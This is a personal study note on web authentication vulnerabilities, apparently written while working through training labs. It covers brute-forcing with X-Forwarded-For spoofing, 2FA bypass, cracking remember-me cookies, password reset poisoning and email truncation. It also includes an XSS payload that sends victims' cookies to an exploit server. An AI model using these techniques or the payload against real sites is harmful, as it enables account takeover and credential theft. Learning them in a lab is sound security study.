
# What Authentication is?

![[password-reset-poisoning.svg]]

**Authentication** is basically the process of verifying the identity of the user. There are 3 types of it:

- Something you **know**, like a password, or the answer to a security question. These called **_knowledge factors_**
- Something you **have**, a physical object, like an USB or a phone. These are called **_possession factors_**
- Something you **are**, like biometrics or patterns behavior. These are called **_inherence factors_**

#### Authentication != Authorization

While authentication is the process, of verifying the user's identity, authorization is the process, that verifies whether a user is allowed to do something. Once a user logged in, and _authenticated_, their permissions depends on what they authorized to. As a normal user, you usually can't delete other's account. 


These can occur when they ***fail to protect*** against brute-force attacks, or when a mis-configuration causes ***broken authentication***, which may can allow to fully bypass it.


# Password-based Login Vulnerabilities

## IP Ban and Response Timing At Brute-Forcing
#### Theory

When you would try to brute force, and there is a rule **bans your IP** if there are too many requests, there is one thing you should try:

If the `X-Forwarded-For` header is allowed _(which you should definitely try)_,  you can set it's value to numbers, which makes different IDs on every brute force guesses, so the rules are ruined (hehehe)

But if you are trying that, you would possibly not get the result you want, because you might be able to enumerate only at once list, if also using the `X-Forwarded-For` header, so you should first get the username. But how?
![[Pasted image 20240904172916.png]]

First, you should check at the repeater, that if a username is correct, but the password may not, it's looking after a pair at the database == the results will come slower. If this is true on your case, you're good to go!

There are options at the intruder, which checks how long does it takes, to guess the good username, with a bad password: these are: `Response Received` and `Response Completed`

#### Practical

First, you have to set the payload type to **Pitchfork**, and the value to the `X-Forwarded-For` to
![[Pasted image 20240904173535.png]]
(make sure that the `Min fraction digits` are set to **0**)

Then select the correct user wordlist to the _payload set 2_, and you're good to go.

![[Pasted image 20240904174159.png]]

By selecting at the 3 dot at the top right corner, and selecting the 2 filter, you can see that there is a possible username, which is **arlington**. Congrats! You've just enumerated the username by filtering the time, avoiding the IP ban :D

**----** Note: at the password comparing progress, you shouldn't look after the response completed column as before, but the status code, lol


## Flawed Brute-Force Protection

The 2 most common ways, to slow down brute-force attacks, are:

- Locking the account if there are too many requests
- Blocking the attacker's IP address in case of too many requests

In some cases, if the attacker successfully logs in, it will reset the IP ban. It means you only have to log in to your own account every few attempts. In this case, setting your own credentials throught the wordlist can be enough

### Practice

If we try to log in with wrong credentials, we can observe that only the 3rd attempt will block us. It means, that if every 3rd try is correct, we can continue brute forcing without getting IP banned. Well, it's kind of a disgusting method, but we can reach this by setting every 3rd credentials of the list to our right credential. In a real-case scenario, you wouldn't do that, rather write a short script that puts every 2nd username and password with your credentials. 

### Account Lock

In case of certain suspicious criteria are met (usually a number of failed attempts), the website locks the account. It means, if there is an error, which says that the account is blocked, it means it is a **valid** username, and we can use it to enumerate real accounts

There is no need to explain the practice flow, you can simply still try to brute force the user name, and do a **negative search** after the error message

**----** Note: Account lock can also be useless in case of someone trying credentials from data breaches - each username will be tried once, with the desired password

### User Rate Limiting

In case of an IP block, it can be unblocked in one of the following ways:

- Automatically after a time has elapsed
- Manually by and admin
- Manually by the user, after successfully completing the CAPTCHA

It's a bit better than account locking, but still not the best option: the application may uses JSON to handle the credentials, which can lead us to send all passwords in one request!
![[Pasted image 20240905002548.png]]


# 2FA Authentication Vulnerabilities

## Simple Way

Sometimes, the authentication comes before the verification, which means you can simply drop the 2FA package.

First, take a note of the URL, once logged in
![[Pasted image 20240905023802.png]]

Then, log out and submit the victim's credentials. Once the 2fa page loaded, go to the /my-account?id=$usr$ page


## Flawed 2FA Logic

Sometimes, the security code simply goes through a simple HTTP traffic, and you can clearly see the _verification-code_ parameter. We're basically will skip a verification method, by verifying **wiener**, and then, by sending the **GET** request to the repeater, we can verify after carlos, which will then allow us to brute-force his mfa-code without his password

Capture the **GET** request, and send it to the repeater. Then send the request regularly. After it has processed, and you got to the mfa page, send the following

At the **Repeater:**
![[Pasted image 20240905235220.png]]

Then you can intercept the mfa package, and brute-force the mfa-code value using the **Intruder**
![[Pasted image 20240905235413.png]]
![[Pasted image 20240905235423.png]]
If you send sent the **GET** package with the repeater, it should have updated the authentication process, to authenticate to `carlos`. 

Then set the payload, and wait for the magic number (302)
![[Pasted image 20240905235735.png]]

# Other Mechanism's Vulnerabilities

### Keeping Users Logged In

A common feature is the option to stay logged in. This creates a "remember me token", which is stored in the persistent cookie. 

### Theory

Let's say, that there is a cookie option called "stay-logged-in".
![[Pasted image 20240906005734.png]]

If we decode it in base64, we can see its 
![[Pasted image 20240906005809.png]]
The **username** wiener, and **the password as an md5 hash**: peter. It then drops us to the _my-account_ page. The idea is to crack the hash using this token, and re-encode it to a cookie. The match would show us the user's password's hash, which we can then decode, but looking at the right page, you should be able to authenticate with this cookie only!


### Practical

You can change the value, and send the request to the **Intruder!** The request should look somehow like:
![[Pasted image 20240906010107.png]]

----

FIRST, check if it works properly with the user wiener, and to see that there is an "Update email" function, which we can later use for a grep match
![[Pasted image 20240906010720.png]]

---- 
Then, you can set the following payloads
![[Pasted image 20240906010835.png]]
to encrypt the passwords, give the prefix as a username, and base64-encode the whole hacacare! 


As you **saw** the Update email option, you can set a grep match for it:
![[Pasted image 20240906011020.png]]

Then, the update function should be found, and give back the right password, as the right cookie! 
![[Pasted image 20240906005144.png]]

As you can see, we could have guessed it only by it's length, but in some cases, we won't be able to short them in this way


### Getting the Cookie Via XSS, to Crack the Password

You should somehow see that the comment section **is vulnerable to XSS**! 

```js
<script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>
```

Then, as you're seeing the server logs, you can see the different request from different IP's, and there is an interesting one: 
![[Pasted image 20240906013945.png]]

As you decode the _logged-in_ string, and put the hash into *crackstation.net*, you've just got the password! Or even if you can't crack it, you'll be able to log in with the stolen cookie

### Password Reset

If you don't remember your password, there is a backup-solution, which is getting a password reset. This can be done by:

- email: If the generated password link doesn't expire after a short period, this approach can allow **MITM** attacks
- using a URL: `http://vulnerable-website.com/reset-password?user=victim-user` in this case, you might can simply delete every user you want to, in case of authentication errors. A better option can be an unguessable URL containing a token as a parameter, which expires quickly, and will be deleted right after the password has been reset.
### Broken Logic

If we request a new password, and open the link, we see the POST request uses a parameter, to define which user's password will be changed. You can simply leave the token, and change the `username` value to the victim's. ![[Pasted image 20240909000631.png]]

### Poisoning Via Middleware

After checking that the site also runs in case if the `Referer` header is changed, which means we can might be able to use the `X-Forwarded-Host` header
Or at least, we should check it

![[Pasted image 20240906031220.png]]
And also set the username to the victim, then we are able to see the server logs

![[Pasted image 20240906031138.png]]

### Password Brute-Forcing Via Password Change

When you try to change the password, and you type the 2 new password correctly, but the current password is incorrect, it logs out us for some reason. But if the 2 new passwords are wrong as well, we can see that as long as we don't know the current password, the error message will be `Current Password is incorrect`. 

Which means, by setting the username to carlos, and the 2 password to a separate, if we find a match, the error message won't be the `Current Password is incorrect` == we can spot where we guessed the password

In practical, simply set 2 different new passwords, and wait for the message `New passwords does not match`. 
![[Pasted image 20240906035628.png]]

Then do a negative search for `Current...` 
You should then see the only response, which doesn't contains this message, but the one we want
![[Pasted image 20240906035735.png]]

### Integer overflow via e-mail registration (can be used for anything else)

If you try to register with a long email, you can see that it stores it in an integer, which can only contain at **the latest 255 characters!**. You can see that by trying with a long string, and you should see that the results.
![[Pasted image 20240908213255.png]]


Which will be
![[Pasted image 20240908213310.png]]
You can see that it's been trunicated the e-mail length to 255 characters. It means, if we set an email, like `255characters-with-the-wated-email@wantedemail.itwillbetrunicated`. 

To do this, you can set the e-mail, like `lengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthlengthleng.exploit-0a0f00440323ed81803c8e0301be00a9.exploit-server.net@dontwannacry.com.exploit-0a0f00440323ed81803c8e0301be00a9.exploit-server.net`, which would then give us the results, of 255 characters, which will be: ![[Pasted image 20240908213818.png]]

(The plot is to access the admin panel, which only accepts accounts with the e-mail `@dontwannacry.com`)

!!! Conclusion: look after **what can be trunicated, and accepted by bad handling of the output!**

### Careless type of e-mail validitation

The plot is the same: the admin interface is only available for users with the e-mail _...@dontwannacry.com_. You can register an account, and you can see at the `update email` section, that it doesn't validates the input, and you can set almost anything. 

Simply registered a user, and changed the email address to what we want. 
![[Pasted image 20240908215148.png]]

From now on, I am able to access the admin panel, because of an **inconsistent security control**

